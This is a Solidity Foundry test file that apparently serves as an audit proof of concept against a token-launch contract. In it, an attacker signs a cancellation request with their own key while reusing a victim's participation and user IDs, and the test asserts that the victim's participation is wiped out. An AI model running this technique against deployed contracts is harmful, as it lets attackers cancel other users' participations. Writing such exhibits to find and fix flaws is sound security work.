// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_378_L00_r5 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupLaunchGroup();

        // Victim participates
        ParticipationRequest memory req = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), _getCurrencyAmount(req.launchGroupId, req.currency, req.tokenAmount));
        launch.participate(req, sig);
        vm.stopPrank();

        uint256 pk = 0xA11CE;
        address attacker = vm.addr(pk);
        _attacker(attacker);
        _victim(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        // Attacker reuses victim's participationId/userId, sets userAddress to self
        CancelParticipationRequest memory creq = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: testUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory asig = _signRequestWithSigner(abi.encode(creq), pk);

        vm.prank(attacker);
        bool ok;
        try launch.cancelParticipation(creq, asig) {
            ok = true;
        } catch {
            ok = false;
        }
        assertTrue(ok, "attacker could not cancel victim participation");

        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        assertEq(info.tokenAmount, 0, "victim participation not cancelled");
    }
}
